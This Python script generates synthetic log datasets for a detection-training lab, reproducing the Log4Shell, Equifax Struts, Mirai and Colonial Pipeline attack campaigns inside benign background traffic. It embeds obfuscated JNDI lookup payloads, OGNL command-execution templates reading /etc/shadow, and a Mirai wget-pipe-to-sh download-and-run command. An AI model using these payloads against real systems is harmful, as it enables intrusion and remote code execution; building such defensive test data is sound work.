#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
generate_datasets.py — Gerçekçi olay veri seti üretici (tohumlanmış/tekrarlanabilir)
===================================================================================
Bu betik, her olay için GERÇEK bir kurumun loglarına benzeyen veri üretir:
çoğunlukla iyi huylu arka plan trafiği + içine gömülü gerçek saldırı kampanyası.
Böylece tespit aracı, gerçek bir SOC'ta olduğu gibi "gürültüden sinyali ayırmak"
zorunda kalır. Veri izole laboratuvar/eğitim amaçlıdır; gerçek bir kurbandan
alınmış kayıt DEĞİLDİR, gerçek kampanyaların sadık bir yeniden üretimidir.

random.seed sabit olduğu için çıktı tekrarlanabilir (testler ve raporlar stabil).

Çalıştır:  python lab/generate_datasets.py
"""
from __future__ import annotations

import os
import random
import sys
from datetime import datetime, timedelta, timezone

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SD = os.path.join(ROOT, "sample_data")
sys.path.insert(0, ROOT)
from mirai_detector import DEFAULT_CREDS            # gerçek Mirai cred tablosu
from colonial_detector import DORMANT_ACCOUNTS, OFFICE_PREFIXES

random.seed(1337)
_MONTHS = ["Jan", "Feb", "Mar", "Apr", "May", "Jun",
           "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"]


def apache_t(dt: datetime) -> str:
    return f"{dt.day:02d}/{_MONTHS[dt.month-1]}/{dt.year}:{dt:%H:%M:%S} +0000"


def iso_t(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


# İyi huylu havuzlar (gerçekçi)
BENIGN_UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/96.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:94.0) Gecko/20100101 Firefox/94.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_1 like Mac OS X) Safari/604.1",
    "python-requests/2.26.0", "curl/7.68.0",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
]
BENIGN_PATHS = [
    "/", "/index.html", "/urunler", "/urunler/142", "/sepet", "/login",
    "/dashboard", "/api/v1/status", "/api/v1/orders", "/iletisim",
    "/static/app.js", "/favicon.ico", "/robots.txt", "/search?q=log4j+guncelleme",
    "/urunler?fiyat=${total}&adet=2",   # zararsız şablon ifadesi (tuzak)
]
BENIGN_IPS = [f"198.51.100.{i}" for i in range(10, 60)] + \
             [f"203.0.113.{i}" for i in range(10, 60)] + \
             [f"192.0.2.{i}" for i in range(10, 60)]


def rnd_ip(pool):
    return random.choice(pool)


# ---------------------------------------------------------------------------
# 1) Log4Shell
# ---------------------------------------------------------------------------
def _l4s_payload(host, port):
    proto = random.choice(["ldap", "ldap", "ldap", "rmi", "dns", "ldaps"])
    p = random.choice([
        lambda: f"${{jndi:{proto}://{host}:{port}/a}}",
        lambda: f"${{${{lower:j}}ndi:${{lower:l}}dap://{host}:{port}/a}}",
        lambda: f"${{${{::-j}}${{::-n}}${{::-d}}${{::-i}}:ldap://{host}:{port}/a}}",
        lambda: f"${{jndi:${{lower:l}}${{lower:d}}a${{lower:p}}://{host}:{port}/a}}",
        lambda: f"${{${{env:X:-j}}ndi:ldap://{host}:{port}/a}}",
        lambda: f"${{${{sys:x:-j}}ndi:rmi://{host}:{port}/a}}",
        lambda: f"${{${{upper:J}}${{lower:n}}di:ldap://{host}:{port}/a}}",
    ])
    return p()


def gen_log4shell(attack=True):
    start = datetime(2021, 12, 10, 8, 0, 0, tzinfo=timezone.utc)
    lines, conn = [], []
    # İyi huylu arka plan trafiği
    for _ in range(220 if attack else 160):
        dt = start + timedelta(seconds=random.randint(0, 36000))
        ip = rnd_ip(BENIGN_IPS)
        path = random.choice(BENIGN_PATHS)
        ua = random.choice(BENIGN_UA)
        status = random.choice([200, 200, 200, 304, 404])
        lines.append((dt, f'{ip} - - [{apache_t(dt)}] "GET {path} HTTP/1.1" {status} '
                          f'{random.randint(0,4096)} "-" "{ua}"'))
    # İyi huylu outbound (DB/cache/guncelleme)
    for _ in range(12):
        dt = start + timedelta(seconds=random.randint(0, 36000))
        conn.append((dt, f'{iso_t(dt)} java 172.20.0.2 172.20.0.{random.choice([3,4,5])} '
                         f'{random.choice([5432,6379,443])} TCP'))

    if attack:
        scanners = ["45.155.205.233", "185.220.101.5", "91.240.118.172",
                    "194.165.16.9", "162.247.74.27", "23.129.64.100",
                    "171.25.193.78", "104.244.76.13", "51.75.64.23",
                    "193.218.118.167", "89.234.157.254", "199.195.251.84",
                    "45.153.160.140", "209.141.49.178", "185.56.80.65", "176.10.99.200"]
        for ip in scanners:
            heavy = random.random() < 0.4
            n = random.randint(9, 16) if heavy else random.randint(1, 4)
            t0 = start + timedelta(seconds=random.randint(3600, 32000))
            port = random.choice([1389, 389, 636, 1099, 1098])
            for k in range(n):
                dt = t0 + timedelta(seconds=k * random.randint(1, 5))
                payload = _l4s_payload(ip, port)
                where = random.choice(["ua", "ua", "path", "referer"])
                if where == "ua":
                    line = f'{ip} - - [{apache_t(dt)}] "GET / HTTP/1.1" 200 1534 "-" "{payload}"'
                elif where == "referer":
                    line = f'{ip} - - [{apache_t(dt)}] "GET / HTTP/1.1" 200 1534 "{payload}" "curl/7.68.0"'
                else:
                    enc = payload.replace("$", "%24").replace("{", "%7b").replace("}", "%7d").replace(":", "%3a").replace("/", "%2f")
                    line = f'{ip} - - [{apache_t(dt)}] "GET /s?q={enc} HTTP/1.1" 200 410 "-" "python-requests/2.26.0"'
                lines.append((dt, line))
            # Başarılı sömürüler callback yapar
            if random.random() < 0.5:
                cb = t0 + timedelta(seconds=2)
                conn.append((cb, f'{iso_t(cb)} java 172.20.0.2 {ip} {port} TCP'))

    lines.sort(key=lambda x: x[0]); conn.sort(key=lambda x: x[0])
    acc = "\n".join(l for _, l in lines) + "\n"
    cn = "# <iso_time> <proc> <src_ip> <dst_ip> <dst_port> <proto>\n" + \
         "\n".join(l for _, l in conn) + "\n"
    return acc, cn


# ---------------------------------------------------------------------------
# 2) Equifax (Struts OGNL)
# ---------------------------------------------------------------------------
_OGNL = [
    "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#cmd='{c}').(#p=new java.lang.ProcessBuilder(#cmd)).(#p.start())}",
    "%{(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#cmd='{c}').(@java.lang.Runtime@getRuntime().exec(#cmd))}",
    "%{(#cmd='{c}').(#p=new java.lang.ProcessBuilder(#cmd)).(#p.start())}",
    "%{(#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].getWriter())}",
]
_CMDS = ["whoami", "id", "cat /etc/passwd", "uname -a", "ls -la /root", "cat /etc/shadow"]


def gen_equifax(attack=True):
    start = datetime(2017, 5, 13, 0, 0, 0, tzinfo=timezone.utc)
    reqs, procs = [], []
    for _ in range(140 if attack else 120):
        dt = start + timedelta(seconds=random.randint(0, 36000))
        ip = rnd_ip(BENIGN_IPS)
        ct = random.choice(["application/json", "application/json; charset=utf-8",
                            "multipart/form-data; boundary=----WebKitFormBoundary",
                            "application/x-www-form-urlencoded", "-", "text/html"])
        path = random.choice(["/", "/api/orders", "/login", "/struts2-showcase/index.action", "/urunler"])
        meth = random.choice(["GET", "POST", "POST"])
        reqs.append((dt, f'{iso_t(dt)} {ip} {meth} {path} 200 "{ct}"'))
    # İyi huylu süreç olayları
    for _ in range(14):
        dt = start + timedelta(seconds=random.randint(0, 36000))
        procs.append((dt, random.choice([
            f'{iso_t(dt)} java java "GC task thread"',
            f'{iso_t(dt)} cron sh "/bin/sh /opt/backup.sh"',
            f'{iso_t(dt)} systemd java "/usr/bin/java -jar app.jar"'])))

    if attack:
        attackers = ["203.0.113.77", "45.138.158.32", "94.102.49.190",
                     "185.191.171.5", "193.27.228.99", "212.70.149.71"]
        for ip in attackers:
            heavy = random.random() < 0.4
            n = random.randint(5, 10) if heavy else random.randint(1, 3)
            t0 = start + timedelta(seconds=random.randint(1200, 30000))
            success = random.random() < 0.6
            for k in range(n):
                dt = t0 + timedelta(seconds=k * random.randint(1, 6))
                tpl = random.choice(_OGNL)
                ct = tpl.replace("{c}", random.choice(_CMDS))
                reqs.append((dt, f'{iso_t(dt)} {ip} POST /struts2-showcase/upload.action 200 "{ct}"'))
            if success:
                for k in range(random.randint(1, 3)):
                    dt = t0 + timedelta(seconds=2 + k)
                    procs.append((dt, f'{iso_t(dt)} java {random.choice(["sh","bash"])} '
                                      f'"/bin/sh -c {random.choice(_CMDS)}"'))

    reqs.sort(key=lambda x: x[0]); procs.sort(key=lambda x: x[0])
    r = "# <iso_time> <ip> <method> <path> <status> \"<content_type>\"\n" + \
        "\n".join(l for _, l in reqs) + "\n"
    p = "# <iso_time> <parent_proc> <child_proc> \"<cmdline>\"\n" + \
        "\n".join(l for _, l in procs) + "\n"
    return r, p


# ---------------------------------------------------------------------------
# 3) Mirai (telnet)
# ---------------------------------------------------------------------------
def gen_mirai(attack=True):
    start = datetime(2016, 9, 1, 0, 0, 0, tzinfo=timezone.utc)
    lines = []
    good_ips = ["198.51.100.21", "198.51.100.22", "10.0.4.12"]
    strong = ["S3cure!Pass2016", "Op3rator#2016", "Adm1n$2016"]
    # İyi huylu yönetici trafiği
    for _ in range(18):
        dt = start + timedelta(seconds=random.randint(0, 80000))
        ip = random.choice(good_ips)
        if random.random() < 0.3:
            lines.append((dt, f'{iso_t(dt)} {ip} LOGIN_FAIL netadmin wrongpass'))
            dt += timedelta(seconds=8)
        lines.append((dt, f'{iso_t(dt)} {ip} LOGIN_OK netadmin {random.choice(strong)}'))
        lines.append((dt + timedelta(seconds=5),
                      f'{iso_t(dt + timedelta(seconds=5))} {ip} CMD "{random.choice(["uptime","df -h","ls -la","cat /proc/cpuinfo","reboot"])}"'))

    if attack:
        creds = list(DEFAULT_CREDS)
        bots = [f"185.165.29.{i}" for i in (2, 7, 19, 33, 48)] + \
               [f"80.82.77.{i}" for i in (33, 139)] + \
               [f"193.201.224.{i}" for i in (5, 77)]
        for ip in bots:
            t0 = start + timedelta(seconds=random.randint(0, 80000))
            attempts = random.sample(creds, random.randint(10, 16))
            dt = t0
            for (u, pw) in attempts:
                lines.append((dt, f'{iso_t(dt)} {ip} LOGIN_FAIL {u} {pw}'.rstrip()))
                dt += timedelta(seconds=random.randint(1, 4))
            if random.random() < 0.5:
                u, pw = random.choice(attempts)
                lines.append((dt, f'{iso_t(dt)} {ip} LOGIN_OK {u} {pw}'.rstrip()))
                lines.append((dt + timedelta(seconds=3),
                              f'{iso_t(dt + timedelta(seconds=3))} {ip} CMD "enable; system; shell; /bin/busybox MIRAI"'))
                lines.append((dt + timedelta(seconds=5),
                              f'{iso_t(dt + timedelta(seconds=5))} {ip} CMD "busybox wget http://198.51.100.5/bins.sh -O - | sh"'))

    lines.sort(key=lambda x: x[0])
    return "# <iso_time> <src_ip> <event> <user> <pass>  |  CMD \"<cmd>\"\n" + \
           "\n".join(l for _, l in lines) + "\n"


# ---------------------------------------------------------------------------
# 4) Colonial Pipeline (VPN auth)
# ---------------------------------------------------------------------------
def gen_colonial(attack=True):
    start = datetime(2021, 4, 20, tzinfo=timezone.utc)
    users = ["alice", "bob", "carol", "dave", "erin", "frank", "grace"]
    office = ["198.51.100.21", "198.51.100.22", "198.51.100.25", "10.0.4.12", "10.0.4.20"]
    lines = []
    # İyi huylu: iş saatleri, ofis IP, güçlü kimlik
    for d in range(12):
        day = start + timedelta(days=d)
        for _ in range(random.randint(4, 8)):
            u = random.choice(users)
            hour = random.randint(8, 18)
            dt = day.replace(hour=hour, minute=random.randint(0, 59), second=random.randint(0, 59))
            ip = random.choice(office)
            if random.random() < 0.2:
                lines.append((dt, f'{iso_t(dt)} {ip} AUTH_FAIL {u}'))
                dt += timedelta(seconds=20)
            lines.append((dt, f'{iso_t(dt)} {ip} AUTH_OK {u}'))

    if attack:
        foreign = ["91.219.236.166", "45.137.21.9", "193.56.29.55"]
        for acct in ["vpn_legacy", "contractor2019"]:
            day = start + timedelta(days=16)
            ip = random.choice(foreign)
            base = day.replace(hour=random.choice([2, 3, 4]), minute=random.randint(0, 50))
            for k in range(random.randint(3, 6)):
                dt = base + timedelta(seconds=k * 15)
                lines.append((dt, f'{iso_t(dt)} {ip} AUTH_FAIL {acct}'))
            ok = base + timedelta(seconds=120)
            lines.append((ok, f'{iso_t(ok)} {ip} AUTH_OK {acct}'))
            # tekrar eden gece oturumları
            for k in range(random.randint(1, 3)):
                dt = ok + timedelta(minutes=30 * (k + 1))
                lines.append((dt, f'{iso_t(dt)} {ip} AUTH_OK {acct}'))

    lines.sort(key=lambda x: x[0])
    return "# <iso_time> <src_ip> <event> <user>\n" + \
           "\n".join(l for _, l in lines) + "\n"


def _write(name, content):
    with open(os.path.join(SD, name), "w", encoding="utf-8", newline="\n") as f:
        f.write(content)
    print("  yazildi:", name, f"({content.count(chr(10))} satir)")


def main():
    os.makedirs(SD, exist_ok=True)
    print("Gercekci veri setleri uretiliyor (seed=1337)...")
    acc, cn = gen_log4shell(True);  _write("attack_access.log", acc); _write("attack_conn.log", cn)
    acc, cn = gen_log4shell(False); _write("clean_access.log", acc);  _write("clean_conn.log", cn)
    r, p = gen_equifax(True);  _write("equifax_requests.log", r); _write("equifax_proc.log", p)
    r, p = gen_equifax(False); _write("equifax_clean_requests.log", r); _write("equifax_clean_proc.log", p)
    _write("mirai_telnet.log", gen_mirai(True)); _write("mirai_clean.log", gen_mirai(False))
    _write("colonial_auth.log", gen_colonial(True)); _write("colonial_clean.log", gen_colonial(False))
    print("Bitti.")


if __name__ == "__main__":
    main()
